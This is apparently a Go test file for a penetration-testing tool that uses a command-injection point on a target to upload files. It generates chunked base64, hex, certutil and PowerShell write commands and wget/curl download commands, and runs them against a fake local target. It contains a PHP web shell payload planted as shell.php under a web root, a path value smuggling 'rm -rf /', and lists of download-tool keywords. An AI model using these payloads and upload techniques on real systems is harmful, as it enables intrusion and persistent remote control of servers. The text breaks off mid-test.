package server

import (
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"io"
	"mime/multipart"
	"net/http"
	"net/http/httptest"
	"regexp"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/chu0119/pojun/agent"
	"github.com/chu0119/pojun/db"
)

// ---------------------------------------------------------------------------
// 请求包解析 / 标记替换 / 编码
// ---------------------------------------------------------------------------

func TestCmdUploadParseTemplateAndEncoding(t *testing.T) {
	// 表单正文：自动 URL 编码（空格→+，&→%26）
	raw := "POST /upload.php HTTP/1.1\r\nHost: 10.0.0.1:8080\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\ncmd={{cmd}}&x=1"
	tpl, err := parseCmdUploadTemplate(raw, "", "", "")
	if err != nil {
		t.Fatalf("parse form: %v", err)
	}
	if tpl.method != "POST" || tpl.encoding != "query" {
		t.Fatalf("tpl=%+v", tpl)
	}
	req := tpl.render("echo a b&c", cmdUploadDefaultOptions())
	if req.URL != "http://10.0.0.1:8080/upload.php" {
		t.Fatalf("url=%q", req.URL)
	}
	if req.Body != "cmd=echo+a+b%26c&x=1" {
		t.Fatalf("encoded body=%q", req.Body)
	}

	// JSON 正文：JSON 字符串转义
	rawJSON := "POST /api/run HTTP/1.1\nHost: target\nContent-Type: application/json\n\n{\"cmd\":\"{{cmd}}\",\"x\":\"1\"}"
	tpl, err = parseCmdUploadTemplate(rawJSON, "", "", "")
	if err != nil || tpl.encoding != "json" {
		t.Fatalf("parse json err=%v tpl=%+v", err, tpl)
	}
	req = tpl.render(`echo "hi"\n; id`, cmdUploadDefaultOptions())
	var parsed map[string]string
	if err := json.Unmarshal([]byte(req.Body), &parsed); err != nil {
		t.Fatalf("json body invalid after render: %v (%q)", err, req.Body)
	}
	if parsed["cmd"] != `echo "hi"\n; id` {
		t.Fatalf("decoded cmd=%q", parsed["cmd"])
	}

	// URL query 标记
	rawQuery := "GET /run?cmd={{cmd}} HTTP/1.1\nHost: example.com:8080\n\n"
	tpl, err = parseCmdUploadTemplate(rawQuery, "", "", "")
	if err != nil || tpl.encoding != "query" {
		t.Fatalf("parse query err=%v tpl=%+v", err, tpl)
	}
	req = tpl.render("id;uname -a", cmdUploadDefaultOptions())
	if !strings.Contains(req.URL, "cmd=id%3Buname+-a") {
		t.Fatalf("encoded url=%q", req.URL)
	}

	// URL path 标记 + 显式 https
	rawPath := "GET /exec/{{cmd}} HTTP/1.1\nHost: example.com\n\n"
	tpl, err = parseCmdUploadTemplate(rawPath, "https", "", "auto")
	if err != nil || tpl.encoding != "path" {
		t.Fatalf("parse path err=%v tpl=%+v", err, tpl)
	}
	req = tpl.render("echo hi/x", cmdUploadDefaultOptions())
	if req.URL != "https://example.com/exec/echo%20hi%2Fx" {
		t.Fatalf("path url=%q", req.URL)
	}

	// 显式 raw 编码
	rawPlain := "POST /run HTTP/1.1\nHost: h\nContent-Type: application/x-www-form-urlencoded\n\ncmd={{cmd}}"
	tpl, err = parseCmdUploadTemplate(rawPlain, "", "", "raw")
	if err != nil || tpl.encoding != "raw" {
		t.Fatalf("raw parse err=%v tpl=%+v", err, tpl)
	}
	req = tpl.render("echo raw", cmdUploadDefaultOptions())
	if req.Body != "cmd=echo raw" {
		t.Fatalf("raw body=%q", req.Body)
	}

	// 负数：缺少标记 / 缺少 Host
	if _, err := parseCmdUploadTemplate("POST /x HTTP/1.1\nHost: h\n\ncmd=id", "", "", ""); err == nil || !strings.Contains(err.Error(), "未找到命令执行点标记") {
		t.Fatalf("expected missing marker error, got %v", err)
	}
	if _, err := parseCmdUploadTemplate("POST /x HTTP/1.1\nContent-Type: text/plain\n\n{{cmd}}", "", "", ""); err == nil || !strings.Contains(err.Error(), "Host") {
		t.Fatalf("expected host error, got %v", err)
	}
}

func TestCmdUploadNormalizeValidation(t *testing.T) {
	base := cmdUploadDefaultOptions()
	base.RawRequest = "POST /x HTTP/1.1\nHost: h\n\ncmd={{cmd}}"
	base.RemotePath = "/tmp/a"
	base.Data = []byte("abc")

	if _, _, err := validateCmdUploadRequest(base); err != nil {
		t.Fatalf("valid options rejected: %v", err)
	}
	wgetOnly := base
	wgetOnly.Method = "wget"
	if _, _, err := validateCmdUploadRequest(wgetOnly); err == nil || !strings.Contains(err.Error(), "download_url") {
		t.Fatalf("expected download_url required, got %v", err)
	}
	badURL := wgetOnly
	badURL.DownloadURL = "ftp://example.com/a"
	if _, _, err := validateCmdUploadRequest(badURL); err == nil || !strings.Contains(err.Error(), "http/https") {
		t.Fatalf("expected url validation, got %v", err)
	}
	badPath := base
	badPath.RemotePath = "/tmp/a\";rm -rf /"
	if _, _, err := validateCmdUploadRequest(badPath); err == nil {
		t.Fatalf("expected path quote rejection")
	}
	emptyFile := base
	emptyFile.Data = nil
	if _, _, err := validateCmdUploadRequest(emptyFile); err == nil || !strings.Contains(err.Error(), "文件不能为空") {
		t.Fatalf("expected empty file error, got %v", err)
	}
}

// ---------------------------------------------------------------------------
// 命令生成
// ---------------------------------------------------------------------------

func TestCmdUploadInlineCommandGeneration(t *testing.T) {
	data := bytes.Repeat([]byte("hello-world-"), 20) // 240 bytes

	// echo_base64 分片 + 临时文件 + 解码清理
	cmds, err := buildCmdUploadInlineCommands("echo_base64", "linux", "/tmp/a b.sh", data, 64, true)
	if err != nil {
		t.Fatalf("echo_base64 build: %v", err)
	}
	if len(cmds) < 3 {
		t.Fatalf("expected multiple chunks, got %d", len(cmds))
	}
	if !strings.Contains(cmds[0].Command, "' > '") || !strings.Contains(cmds[1].Command, "' >> '") {
		t.Fatalf("unexpected chunk commands: %q / %q", cmds[0].Command, cmds[1].Command)
	}
	last := cmds[len(cmds)-1].Command
	if !strings.Contains(last, "base64 -d '/tmp/a b.sh.") || !strings.Contains(last, "> '/tmp/a b.sh' && rm -f ") {
		t.Fatalf("unexpected decode command: %q", last)
	}
	// 拼接所有分片 base64 可还原原文件
	var b64 strings.Builder
	reChunk := regexp.MustCompile(`^printf '%s' '([A-Za-z0-9+/=]+)' >>? '.+'$`)
	reSingle := regexp.MustCompile(`^printf '%s' '([A-Za-z0-9+/=]+)' \| base64 -d > '.+'$`)
	for _, c := range cmds[:len(cmds)-1] {
		m := reChunk.FindStringSubmatch(c.Command)
		if m == nil {
			t.Fatalf("chunk not matched: %q", c.Command)
		}
		if len(m[1])%4 != 0 {
			t.Fatalf("chunk length %d not multiple of 4", len(m[1]))
		}
		b64.WriteString(m[1])
	}
	decoded, err := base64.StdEncoding.DecodeString(b64.String())
	if err != nil || !bytes.Equal(decoded, data) {
		t.Fatalf("chunk reassembly mismatch err=%v len=%d", err, len(decoded))
	}
	// cleanup=false 不带 rm -f
	cmdsNoClean, _ := buildCmdUploadInlineCommands("echo_base64", "linux", "/tmp/a", data, 4000, false)
	if strings.Contains(cmdsNoClean[len(cmdsNoClean)-1].Command, "rm -f") {
		t.Fatalf("cleanup=false should not remove temp: %q", cmdsNoClean[len(cmdsNoClean)-1].Command)
	}
	// 单分片直接管道解码
	single, err := buildCmdUploadInlineCommands("echo_base64", "linux", "/tmp/s.php", []byte("<?php ?>"), 1200, true)
	if err != nil || len(single) != 1 || !reSingle.MatchString(single[0].Command) {
		t.Fatalf("single chunk cmds=%v err=%v", single, err)
	}

	// printf_hex
	cmds, err = buildCmdUploadInlineCommands("printf_hex", "linux", "/tmp/bin", data, 100, true)
	if err != nil || len(cmds) < 2 {
		t.Fatalf("printf_hex cmds=%d err=%v", len(cmds), err)
	}
	if !strings.HasPrefix(cmds[0].Command, "printf '%b' '") || !strings.Contains(cmds[0].Command, "> '/tmp/bin'") {
		t.Fatalf("printf_hex first=%q", cmds[0].Command)
	}
	if !strings.Contains(cmds[1].Command, ">> '/tmp/bin'") {
		t.Fatalf("printf_hex second=%q", cmds[1].Command)
	}

	// certificate/base64 windows
	cmds, err = buildCmdUploadInlineCommands("certutil_base64", "windows", `C:\Temp\tool.exe`, data, 64, true)
	if err != nil {
		t.Fatalf("certutil_base64 build: %v", err)
	}
	if !regexp.MustCompile(`^echo [A-Za-z0-9+/=]+>{1,2}"C:\\Temp\\tool\.exe\.[0-9a-f]+\.b64"$`).MatchString(cmds[0].Command) {
		t.Fatalf("certutil chunk cmd=%q", cmds[0].Command)
	}
	last = cmds[len(cmds)-1].Command
	if !strings.Contains(last, `certutil -decode "C:\Temp\tool.exe.`) || !strings.Contains(last, `" "C:\Temp\tool.exe"`) || !strings.Contains(last, `del /f /q`) {
		t.Fatalf("certutil decode cmd=%q", last)
	}

	// powershell_base64
	cmds, err = buildCmdUploadInlineCommands("powershell_base64", "windows", `C:\Temp\a.exe`, data, 1200, true)
	if err != nil || len(cmds) != 2 {
		t.Fatalf("powershell_base64 cmds=%d err=%v", len(cmds), err)
	}
	if !strings.Contains(cmds[1].Command, "[IO.File]::WriteAllBytes('C:\\Temp\\a.exe'") {
		t.Fatalf("powershell decode=%q", cmds[1].Command)
	}

	// python/php base64
	cmds, err = buildCmdUploadInlineCommands("python_base64", "linux", "/tmp/x", data, 4000, true)
	if err != nil || len(cmds) != 1 || !strings.HasPrefix(cmds[0].Command, "python3 -c '") {
		t.Fatalf("python_base64 cmds=%v err=%v", cmds, err)
	}
	cmds, err = buildCmdUploadInlineCommands("php_base64", "linux", "/tmp/x", data, 4000, true)
	if err != nil || len(cmds) != 1 || !strings.HasPrefix(cmds[0].Command, "php -r '") {
		t.Fatalf("php_base64 cmds=%v err=%v", cmds, err)
	}

	// OS 不兼容
	if _, err := buildCmdUploadInlineCommands("certutil_base64", "linux", "/tmp/a", data, 1200, true); err == nil {
		t.Fatal("certutil_base64 should reject linux")
	}
	if _, err := buildCmdUploadInlineCommands("echo_base64", "windows", `C:\a`, data, 1200, true); err == nil {
		t.Fatal("echo_base64 should reject windows")
	}
}

func TestCmdUploadDownloadCommandGeneration(t *testing.T) {
	urlStr := "http://10.0.0.5:18080/tool.bin"
	path := "/tmp/tool.bin"
	check, dl, label, err := buildCmdUploadDownload("wget", "linux", urlStr, path, "10.0.0.5", 18080)
	if err != nil || label != "wget" {
		t.Fatalf("wget err=%v label=%q", err, label)
	}
	if !strings.Contains(check, "wget -q --spider -T 5") || !strings.Contains(check, urlStr) {
		t.Fatalf("wget check=%q", check)
	}
	if !strings.Contains(dl, "wget -q -O '/tmp/tool.bin'") || !strings.Contains(dl, urlStr) {
		t.Fatalf("wget dl=%q", dl)
	}

	check, dl, _, err = buildCmdUploadDownload("curl", "linux", urlStr, path, "10.0.0.5", 18080)
	if err != nil || !strings.Contains(check, "curl -fsSI") || !strings.Contains(dl, "curl -fsSL") {
		t.Fatalf("curl check=%q dl=%q err=%v", check, dl, err)
	}

	check, dl, _, err = buildCmdUploadDownload("powershell", "windows", urlStr, `C:\Temp\tool.exe`, "10.0.0.5", 18080)
	if err != nil || !strings.Contains(check, "TcpClient") || !strings.Contains(dl, "Invoke-WebRequest") || !strings.Contains(dl, `-OutFile 'C:\Temp\tool.exe'`) {
		t.Fatalf("powershell check=%q dl=%q err=%v", check, dl, err)
	}

	check, dl, _, err = buildCmdUploadDownload("certutil", "windows", urlStr, `C:\Temp\tool.exe`, "10.0.0.5", 18080)
	if err != nil || !strings.Contains(check, "TcpClient") || !strings.Contains(dl, "certutil -urlcache -split -f") {
		t.Fatalf("certutil check=%q dl=%q err=%v", check, dl, err)
	}

	// 不兼容 OS
	if _, _, _, err := buildCmdUploadDownload("powershell", "linux", urlStr, "/tmp/a", "10.0.0.5", 80); err == nil {
		t.Fatal("powershell should reject linux")
	}
	if _, _, _, err := buildCmdUploadDownload("wget", "windows", urlStr, `C:\a`, "10.0.0.5", 80); err == nil {
		t.Fatal("wget should reject windows")
	}
}

// ---------------------------------------------------------------------------
// 假命令执行端点：解析命令并模拟目标行为，用于端到端测试引擎
// ---------------------------------------------------------------------------

type fakeCmdExecTarget struct {
	mu           sync.Mutex
	commands     []string
	files        map[string][]byte
	b64tmp       map[string]string
	echoCapable  bool
	osType       string
	netReachable bool
	downloadURL  string
	downloadData []byte
	server       *httptest.Server
}

var (
	fakeEchoProbeRe  = regexp.MustCompile(`^echo (pojun[0-9a-f]+)$`)
	fakeB64SingleRe  = regexp.MustCompile(`^printf '%s' '([A-Za-z0-9+/=]+)' \| base64 -d > '(.+)'$`)
	fakeB64ChunkRe   = regexp.MustCompile(`^printf '%s' '([A-Za-z0-9+/=]+)' (>|>>) '(.+)'$`)
	fakeB64DecodeRe  = regexp.MustCompile(`^base64 -d '([^']+)' > '([^']+)'(?: && rm -f '([^']+)')?$`)
	fakePrintfHexRe  = regexp.MustCompile(`^printf '%b' '((?:\\0[0-7]{3})*)' (>|>>) '(.+)'$`)
	fakeCertEchoRe   = regexp.MustCompile(`^echo ([A-Za-z0-9+/=]+)(>|>>)"(.+)"$`)
	fakeCertDecodeRe = regexp.MustCompile(`certutil -decode "([^"]+)" "([^"]+)"`)
	fakeVerifyPathRe = regexp.MustCompile(`(?:sha256sum |md5sum |wc -c < )'([^']+)'`)
	fakeWinVerifyRe  = regexp.MustCompile(`certutil -hashfile "([^"]+)" SHA256`)
	fakeWinSizeRe    = regexp.MustCompile(`for %I in \("([^"]+)"\)`)
	fakeNetOKRe      = regexp.MustCompile(`POJUN_NET_OK_([0-9a-f]+)`)
	fakeNetFailRe    = regexp.MustCompile(`POJUN_NET_FAIL_([0-9a-f]+)`)
)

func newFakeCmdExecTarget(t *testing.T, echoCapable bool, osType string, reachable bool, fileData []byte) *fakeCmdExecTarget {
	t.Helper()
	f := &fakeCmdExecTarget{
		files:        map[string][]byte{},
		b64tmp:       map[string]string{},
		echoCapable:  echoCapable,
		osType:       osType,
		netReachable: reachable,
		downloadData: append([]byte(nil), fileData...),
	}
	mux := http.NewServeMux()
	mux.HandleFunc("/cmd", func(w http.ResponseWriter, r *http.Request) {
		if r.Method != http.MethodPost {
			http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
			return
		}
		_ = r.ParseForm()
		cmd := r.FormValue("cmd")
		f.mu.Lock()
		f.commands = append(f.commands, cmd)
		out := f.handleLocked(cmd)
		f.mu.Unlock()
		if f.echoCapable {
			_, _ = io.WriteString(w, out)
			return
		}
		// 无回显：不返回命令输出
		_, _ = io.WriteString(w, "ok")
	})
	f.server = httptest.NewServer(mux)
	f.downloadURL = f.server.URL + "/file.bin"
	t.Cleanup(f.server.Close)
	return f
}

func (f *fakeCmdExecTarget) handleLocked(cmd string) string {
	// 连通性检测（带 OK/FAIL 标记）
	if m := fakeNetOKRe.FindStringSubmatch(cmd); m != nil {
		if f.netReachable && strings.Contains(cmd, f.downloadURL) {
			return "POJUN_NET_OK_" + m[1] + "\n"
		}
		if fail := fakeNetFailRe.FindStringSubmatch(cmd); fail != nil {
			return "POJUN_NET_FAIL_" + fail[1] + "\n"
		}
		return "POJUN_NET_FAIL\n"
	}
	// 盲执行组合命令（check && download）
	if !f.echoCapable && strings.Contains(cmd, "&&") {
		for _, kw := range []string{"wget -q -O ", "curl -fsSL ", "certutil -urlcache", "Invoke-WebRequest", "bitsadmin /transfer"} {
			if strings.Contains(cmd, kw) {
				if f.netReachable {
					f.recordDownloadLocked(cmd)
				}
				return ""
			}
		}
	}
	if fakeEchoProbeRe.MatchString(cmd) {
		if f.echoCapable {
			return strings.TrimPrefix(cmd, "echo ") + "\n"
		}
		return ""
	}
	if cmd == "uname -s" {
		if f.osType == "linux" {
			return "Linux\n"
		}
		return "uname: not found\n"
	}
	if cmd == "ver" {
		if f.osType == "windows" {
			return "Microsoft Windows [Version 10.0.19045]\n"
		}
		return "ver: not found\n"
	}
	// 校验命令
	if strings.Contains(cmd, "sha256sum ") || strings.Contains(cmd, "md5sum ") || strings.Contains(cmd, "wc -c < ") {
		if m := fakeVerifyPathRe.FindStringSubmatch(cmd); m != nil {
			if data, ok := f.files[m[1]]; ok {
				sum := sha256.Sum256(data)
				return hex.EncodeToString(sum[:]) + "  " + m[1] + "\n"
			}
		}
		return "No such file or directory\n"
	}
	if m := fakeWinVerifyRe.FindStringSubmatch(cmd); m != nil {
		if data, ok := f.files[m[1]]; ok {
			sum := sha256.Sum256(data)
			hexStr := hex.EncodeToString(sum[:])
			var parts []string
			for i := 0; i < len(hexStr); i += 2 {
				parts = append(parts, hexStr[i:i+2])
			}
			return strings.Join(parts, " ") + "\n"
		}
		return "The system cannot find the file specified.\n"
	}
	if m := fakeWinSizeRe.FindStringSubmatch(cmd); m != nil {
		if data, ok := f.files[m[1]]; ok {
			return strconv.Itoa(len(data)) + "\n"
		}
		return "\n"
	}
	// 内联写入：echo_base64 单分片
	if m := fakeB64SingleRe.FindStringSubmatch(cmd); m != nil {
		if data, err := base64.StdEncoding.DecodeString(m[1]); err == nil {
			f.files[m[2]] = data
		}
		return ""
	}
	// 内联写入：分片到临时文件
	if m := fakeB64ChunkRe.FindStringSubmatch(cmd); m != nil {
		if m[2] == ">" {
			f.b64tmp[m[3]] = m[1]
		} else {
			f.b64tmp[m[3]] += m[1]
		}
		return ""
	}
	// 内联写入：base64 解码落盘
	if m := fakeB64DecodeRe.FindStringSubmatch(cmd); m != nil {
		if raw, ok := f.b64tmp[m[1]]; ok {
			if data, err := base64.StdEncoding.DecodeString(raw); err == nil {
				f.files[m[2]] = data
			}
			if m[3] != "" {
				delete(f.b64tmp, m[1])
			}
		}
		return ""
	}
	// 内联写入：printf 八进制（每个字节生成 \0OOO，共 5 字符）
	if m := fakePrintfHexRe.FindStringSubmatch(cmd); m != nil {
		var chunk []byte
		esc := m[1]
		for i := 0; i+5 <= len(esc); i += 5 {
			if esc[i] != '\\' || esc[i+1] != '0' {
				continue
			}
			v, err := strconv.ParseUint(esc[i+2:i+5], 8, 16)
			if err == nil {
				chunk = append(chunk, byte(v))
			}
		}
		if m[2] == ">" {
			f.files[m[3]] = chunk
		} else {
			f.files[m[3]] = append(f.files[m[3]], chunk...)
		}
		return ""
	}
	// Windows certutil echo base64
	if m := fakeCertEchoRe.FindStringSubmatch(cmd); m != nil {
		if m[2] == ">" {
			f.b64tmp[m[3]] = m[1]
		} else {
			f.b64tmp[m[3]] += m[1]
		}
		return ""
	}
	if m := fakeCertDecodeRe.FindStringSubmatch(cmd); m != nil {
		if raw, ok := f.b64tmp[m[1]]; ok {
			if data, err := base64.StdEncoding.DecodeString(raw); err == nil {
				f.files[m[2]] = data
			}
		}
		return ""
	}
	// 下载命令
	for _, kw := range []string{"wget -q -O ", "curl -fsSL ", "certutil -urlcache -split -f", "Invoke-WebRequest", "bitsadmin /transfer", "urllib.request.urlretrieve", "file_get_contents"} {
		if strings.Contains(cmd, kw) {
			if f.netReachable {
				f.recordDownloadLocked(cmd)
			}
			return ""
		}
	}
	return ""
}

func (f *fakeCmdExecTarget) recordDownloadLocked(cmd string) {
	// 下载到测试约定的远程路径；解析常见写法
	for _, re := range []*regexp.Regexp{
		regexp.MustCompile(`-O '([^']+)'`),
		regexp.MustCompile(`-o '([^']+)'`),
		regexp.MustCompile(`-OutFile '([^']+)'`),
		regexp.MustCompile(`certutil -urlcache -split -f "[^"]+" "([^"]+)"`),
	} {
		if m := re.FindStringSubmatch(cmd); m != nil {
			f.files[m[1]] = append([]byte(nil), f.downloadData...)
			return
		}
	}
	f.files["/tmp/downloaded"] = append([]byte(nil), f.downloadData...)
}

func (f *fakeCmdExecTarget) rawRequest(host string) string {
	return "POST /cmd HTTP/1.1\r\nHost: " + host + "\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\ncmd={{cmd}}"
}

func (f *fakeCmdExecTarget) host() string {
	return strings.TrimPrefix(f.server.URL, "http://")
}

func (f *fakeCmdExecTarget) snapshotCommands() []string {
	f.mu.Lock()
	defer f.mu.Unlock()
	return append([]string(nil), f.commands...)
}

// ---------------------------------------------------------------------------
// 引擎测试
// ---------------------------------------------------------------------------

// cmdUploadTestEnv starts a real server on the shared test PG with one running
// task so the engine's task-context + scope guards can be exercised end to end.
func cmdUploadTestEnv(t *testing.T) (*Server, int64) {
	t.Helper()
	m, err := NewManager(t.TempDir(), "")
	if err != nil {
		t.Skipf("postgres unavailable (%v)", err)
	}
	t.Cleanup(func() { _ = m.Close() })
	s := newTestServer(t, context.Background(), m, t.TempDir(), t.TempDir(), t.TempDir())
	var expID, taskID int64
	if err := m.pg.QueryRow(`INSERT INTO explorations(goal,status) VALUES('cmd upload test','open') RETURNING id`).Scan(&expID); err != nil {
		t.Fatalf("insert exploration: %v", err)
	}
	if err := m.pg.QueryRow(`INSERT INTO tasks(name,goal,description,status,exploration_id) VALUES('cmd upload test','x','x','running',$1) RETURNING id`, expID).Scan(&taskID); err != nil {
		t.Fatalf("insert task: %v", err)
	}
	t.Cleanup(func() {
		_, _ = m.pg.Exec(`DELETE FROM tasks WHERE id=$1`, taskID)
		_, _ = m.pg.Exec(`DELETE FROM explorations WHERE id=$1`, expID)
	})
	return s, taskID
}

func TestCmdUploadEngineAutoInlineSingleChunk(t *testing.T) {
	fileData := []byte("<?php @eval($_POST['pass']); ?>")
	fake := newFakeCmdExecTarget(t, true, "linux", false, nil)
	srv, taskID := cmdUploadTestEnv(t)
	opts := cmdUploadDefaultOptions()
	opts.TaskID = taskID
	opts.RawRequest = fake.rawRequest(fake.host())
	opts.RemotePath = "/var/www/html/upload/shell.php"
	opts.FileName = "shell.php"
	opts.Data = fileData
	opts.Method = "auto"
	opts.OS = "auto"
	var progressLines []string
	res := srv.cmdUploadRun(context.Background(), opts, func(phase string, cur, total int, line string) {
		if line != "" {
			progressLines = append(progressLines, line)
		}
	})
	if !res.Success || !res.Verified || res.Method != "echo_base64" || res.OS != "linux" || !res.EchoCapable {
		t.Fatalf("unexpected result: %+v", res)
	}
	fake.mu.Lock()
	got := append([]byte(nil), fake.files["/var/www/html/upload/shell.php"]...)
	fake.mu.Unlock()
	if !bytes.Equal(got, fileData) {
		t.Fatalf("uploaded content mismatch: %q", got)
	}
	cmds := fake.snapshotCommands()
	if len(cmds) < 4 {
		t.Fatalf("expected probe/detect/write/verify commands, got %v", cmds)
	}
	if !strings.Contains(strings.Join(cmds, "\n"), "echo ") {
		t.Fatalf("missing probe command: %v", cmds)
	}
	if len(progressLines) == 0 {
		t.Fatal("expected progress lines")
	}
}

func TestCmdUploadEngineInlineChunked(t *testing.T) {
	fileData := bytes.Repeat([]byte{0x00, 0x01, 0x7f, 0x80, 0xff, 'A', 'B', 'C'}, 18) // 144 bytes
	fake := newFakeCmdExecTarget(t, true, "linux", false, nil)
	srv, taskID := cmdUploadTestEnv(t)
	opts := cmdUploadDefaultOptions()
	opts.TaskID = taskID
	opts.RawRequest = fake.rawRequest(fake.host())
	opts.RemotePath = "/tmp/tool.bin"
	opts.FileName = "tool.bin"
	opts.Data = fileData
	opts.Method = "echo_base64"
	opts.OS = "linux"
	opts.ChunkSize = 64
	opts.Cleanup = true
	res := srv.cmdUploadRun(context.Background(), opts, nil)
	if !res.Success || !res.Verified || res.Method != "echo_base64" {
		t.Fatalf("unexpected result: %+v", res)
	}
	fake.mu.Lock()
	got := append([]byte(nil), fake.files["/tmp/tool.bin"]...)
	tmpCount := len(fake.b64tmp)
	fake.mu.Unlock()
	if !bytes.Equal(got, fileData) {
		t.Fatalf("chunked upload mismatch len=%d", len(got))
	}
	if tmpCount != 0 || len(fake.files) != 1 {
		t.Fatalf("cleanup should remove remote temp; tmp=%d files=%d", tmpCount, len(fake.files))
	}
	cmds := fake.snapshotCommands()
	joined := strings.Join(cmds, "\n")
	if !strings.Contains(joined, "base64 -d '/tmp/tool.bin.") || !strings.Contains(joined, "&& rm -f") {
		t.Fatalf("missing decode/cleanup commands in %v", cmds)
	}
}

func TestCmdUploadEnginePrintfHexFallback(t *testing.T) {
	fileData := []byte("hello\x00\xffworld")
	fake := newFakeCmdExecTarget(t, true, "linux", false, nil)
	srv, taskID := cmdUploadTestEnv(t)
	opts := cmdUploadDefaultOptions()
	opts.TaskID = taskID
	opts.RawRequest = fake.rawRequest(fake.host())
	opts.RemotePath = "/tmp/x"
	opts.FileName = "x"
	opts.Data = fileData
	opts.Method = "printf_hex"
	opts.OS = "linux"
	res := srv.cmdUploadRun(context.Background(), opts, nil)
	if !res.Success || !res.Verified || res.Method != "printf_hex" {
		t.Fatalf("unexpected result: %+v", res)
	}
	fake.mu.Lock()
	got := append([]byte(nil), fake.files["/tmp/x"]...)
	fake.mu.Unlock()
	if !bytes.Equal(got, fileData) {
		t.Fatalf("printf_hex content mismatch: %q", got)
	}
}

func TestCmdUploadEngineDownloadRequiresURLAndChecksConnectivity(t *testing.T) {
	fileData := bytes.Repeat([]byte("EXE-DATA-"), 100) // 900 bytes
	fake := newFakeCmdExecTarget(t, true, "linux", true, fileData)
	srv, taskID := cmdUploadTestEnv(t)

	// 未提供 download_url：显式下载方案必须报错
	opts := cmdUploadDefaultOptions()
	opts.TaskID = taskID
	opts.RawRequest = fake.rawRequest(fake.host())
	opts.RemotePath = "/tmp/tool.bin"
	opts.FileName = "tool.bin"
	opts.Data = fileData
	opts.Method = "wget"
	opts.OS = "linux"
	res := srv.cmdUploadRun(context.Background(), opts, nil)
	if res.Success || !strings.Contains(res.Error, "download_url") {
		t.Fatalf("expected download_url error, got %+v", res)
	}

	// 提供可达地址：先发连通性检测，再下载并校验
	opts.DownloadURL = fake.downloadURL
	res = srv.cmdUploadRun(context.Background(), opts, nil)
	if !res.Success || !res.Verified || res.Method != "wget" {
		t.Fatalf("download result: %+v", res)
	}
	cmds := fake.snapshotCommands()
	joined := strings.Join(cmds, "\n")
	if !strings.Contains(joined, "wget -q --spider -T 5") || !strings.Contains(joined, "POJUN_NET_OK_") {
		t.Fatalf("missing connectivity check: %v", cmds)
	}
	idxCheck := -1
	idxDownload := -1
	for i, c := range cmds {
		if strings.Contains(c, "--spider") {
			idxCheck = i
		}
		if strings.Contains(c, "wget -q -O '/tmp/tool.bin'") {
			idxDownload = i
		}
	}
	if idxCheck < 0 || idxDownload < 0 || idxCheck >= idxDownload {
		t.Fatalf("connectivity check must precede download: %v", cmds)
	}

	// 目标无法连通下载地址：不执行下载，结果失败且说明连通性失败
	fake2 := newFakeCmdExecTarget(t, true, "linux", false, fileData)
	opts.RawRequest = fake2.rawRequest(fake2.host())
	opts.DownloadURL = fake2.downloadURL
	res = srv.cmdUploadRun(context.Background(), opts, nil)
	if res.Success {
		t.Fatalf("expected failure when unreachable: %+v", res)
	}
	cmds2 := fake2.snapshotCommands()
	for _, c := range cmds2 {
		if strings.Contains(c, "wget -q -O '/tmp/tool.bin'") {
			t.Fatalf("download command must not run when connectivity check fails: %v", cmds2)
		}
	}
	foundNetFail := false
	for _, s := range res.Steps {
		if strings.Contains(s.Title, "连通性检测") && s.Status == "failed" {
			foundNetFail = true
		}
	}
	if !foundNetFail {
		t.Fatalf("missing connectivity failure step: %+v", res.Steps)
	}
}

func TestCmdUploadEngineAutoFallsBackFromDownloadToInline(t *testing.T) {
	// 大于内联小文件阈值，触发 auto 先尝试远程下载
	fileData := bytes.Repeat([]byte("BIG-FILE-"), 1200) // 10800 bytes
	fake := newFakeCmdExecTarget(t, true, "linux", true, fileData)
	srv, taskID := cmdUploadTestEnv(t)
	opts := cmdUploadDefaultOptions()
	opts.TaskID = taskID
	opts.RawRequest = fake.rawRequest(fake.host())
	opts.RemotePath = "/tmp/big.bin"
	opts.FileName = "big.bin"
	opts.Data = fileData
	opts.DownloadURL = fake.downloadURL
	opts.Method = "auto"
	opts.OS = "linux"
	opts.ChunkSize = 4000
	res := srv.cmdUploadRun(context.Background(), opts, nil)
	if !res.Success || !res.Verified {
		t.Fatalf("auto upload failed: %+v", res)
	}
	if res.Method != "wget" {
		t.Fatalf("auto should pick download first for large file, got %s", res.Method)
	}
	fake.mu.Lock()
	got := append([]byte(nil), fake.files["/tmp/big.bin"]...)
	fake.mu.Unlock()
	if !bytes.Equal(got, fileData) {
		t.Fatalf("download fallback content mismatch len=%d", len(got))
	}
}

func TestCmdUploadEngineWindowsCertutilBase64(t *testing.T) {
	fileData := bytes.Repeat([]byte("MZ-WIN-EXE-"), 30) // 330 bytes
	fake := newFakeCmdExecTarget(t, true, "windows", false, nil)
	srv, taskID := cmdUploadTestEnv(t)
	opts := cmdUploadDefaultOptions()
	opts.TaskID = taskID
	opts.RawRequest = fake.rawRequest(fake.host())
	opts.RemotePath = `C:\Temp\tool.exe`
	opts.FileName = "tool.exe"
	opts.Data = fileData
	opts.Method = "certutil_base64"
	opts.OS = "windows"
	opts.ChunkSize = 100 // 4 的倍数? 100 是 4 的倍数
	res := srv.cmdUploadRun(context.Background(), opts, nil)
	if !res.Success || !res.Verified || res.Method != "certutil_base64" {
		t.Fatalf("unexpected result: %+v", res)
	}
	fake.mu.Lock()
	got := append([]byte(nil), fake.files[`C:\Temp\tool.exe`]...)
	fake.mu.Unlock()
	if !bytes.Equal(got, fileData) {
		t.Fatalf("windows upload mismatch: %q", got)
	}
}

func TestCmdUploadEngineBlindCombinesConnectivityGuardWithDownload(t *testing.T) {
	fileData := []byte("blind-content")
	fake := newFakeCmdExecTarget(t, false, "linux", true, fileData)
	srv, taskID := cmdUploadTestEnv(t)
	opts := cmdUploadDefaultOptions()
	opts.TaskID = taskID
	opts.RawRequest = fake.rawRequest(fake.host())
	opts.RemotePath = "/tmp/blind.bin"
	opts.FileName = "blind.bin"
	opts.Data = fileData
	opts.DownloadURL = fake.downloadURL
	opts.Method = "wget"
	opts.OS = "linux"
	res := srv.cmdUploadRun(context.Background(), opts, nil)
	if !res.Success || res.Verified || res.EchoCapable {
		t.Fatalf("blind download result: %+v", res)
	}
	cmds := fake.snapshotCommands()
	found := false
	for _, c := range cmds {
		if strings.Contains(c, "wget -q --spider -T 5") && strings.Contains(c, "&&") && strings.Contains(c, "wget -q -O") {
			found = true
		}
	}
	if !found {
